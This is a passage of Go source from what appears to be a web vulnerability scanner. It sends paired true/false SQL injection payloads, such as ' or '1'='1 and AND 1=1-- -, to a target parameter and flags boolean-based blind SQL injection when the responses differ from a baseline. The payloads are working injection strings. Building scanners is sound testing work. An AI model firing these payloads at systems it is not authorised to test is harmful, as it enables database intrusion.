		{nativeVal + "' or '1'='1", nativeVal + "' and '1'='0", "auth_quoted_or"},
		{nativeVal + "' or 1=1-- a", nativeVal + "' and 1=0-- a", "auth_comment_or"},
		{nativeVal + " or 1>0", nativeVal + " and 1>1", "numeric_or_gt"},
		{nativeVal + " and 1>0", nativeVal + " and 1>1", "numeric_and_gt"},
		{nativeVal + "' AND '1'='1", nativeVal + "' AND '1'='2", "quoted_boolean_and"},
		{nativeVal + "' AND 1=1-- -", nativeVal + "' AND 1=2-- -", "comment_boolean_dash"},
		{nativeVal + "' AND 1=1#", nativeVal + "' AND 1=2#", "comment_boolean_hash"},
		{nativeVal + "' AND 1=1/*", nativeVal + "' AND 1=2/*", "comment_boolean_slash"},
		{nativeVal + `" AND "1"="1"`, nativeVal + `" AND "1"="2"`, "double_quoted_boolean_and"},
		{nativeVal + `" AND 1=1-- -`, nativeVal + `" AND 1=2-- -`, "double_quoted_boolean_dash"},
		{nativeVal + `" AND 1=1#`, nativeVal + `" AND 1=2#`, "double_quoted_boolean_hash"},
		{nativeVal + " AND 1=1", nativeVal + " AND 1=2", "numeric_boolean_and"},
		{nativeVal + " AND 1=1-- -", nativeVal + " AND 1=2-- -", "numeric_boolean_dash"},
		{nativeVal + "') AND ('1'='1", nativeVal + "') AND ('1'='2", "parenthesized_boolean"},
		{"' OR '1'='1", "' OR '1'='2", "quoted_boolean_or"},
		{" OR 1=1", " OR 1=2", "numeric_boolean_or"},
	}

	var out []ModuleFinding
	pairsAttempted := 0
	requestsDelivered := 0
	defer func() {
		r.emitSQLiCoverage("sqli_boolean_probe_coverage", target, map[string]interface{}{
			"pairs_attempted": pairsAttempted, "requests_delivered": requestsDelivered,
			"verification_skipped": false,
		})
	}()
	for _, p := range pairs {
		if ctx.Err() != nil {
			break
		}

		pairsAttempted++
		// 1. Probe TRUE condition
		rrTrue, errTrue := r.probeForModule(ctx, "sqli", target, p.trueVal)
		if errTrue != nil {
			continue
		}
		requestsDelivered++

		// 2. Probe FALSE condition
		rrFalse, errFalse := r.probeForModule(ctx, "sqli", target, p.falseVal)
		if errFalse != nil {
			continue
		}
		requestsDelivered++

		trueLen := len(rrTrue.Response.Body)
		falseLen := len(rrFalse.Response.Body)
		baseLen := len(baseline.Response.Body)

		lenDiff := falseLen - trueLen
		if lenDiff < 0 {
			lenDiff = -lenDiff
		}

		baseDiff := trueLen - baseLen
		if baseDiff < 0 {
			baseDiff = -baseDiff
		}

		if (baseDiff < (baseLen/5+50) || rrTrue.Response.StatusCode == baseline.Response.StatusCode) &&
			(rrFalse.Response.StatusCode != rrTrue.Response.StatusCode || lenDiff > (trueLen/10+20)) {
			signal := "boolean_differential"
			payloadObj := defaultPayload("sqli", p.variant, p.trueVal, signal)
			f := r.verifyAndBuild(ctx, "sqli", target, payloadObj, baseline, rrTrue, signal, false, false, "", "")
			if f != nil {
				f.Title = "Boolean-Based Blind SQL Injection"
				f.Severity = "critical"
				f.Description = fmt.Sprintf("The parameter '%s' evaluated true predicate '%s' identically to baseline (HTTP %d, %d bytes) while false predicate '%s' altered response state (HTTP %d, %d bytes).", target.Parameter, p.trueVal, rrTrue.Response.StatusCode, trueLen, p.falseVal, rrFalse.Response.StatusCode, falseLen)
				r.recordFinding(ctx, &out, f, "sqli", signal)
				break
			}
		}
	}
	return out
}
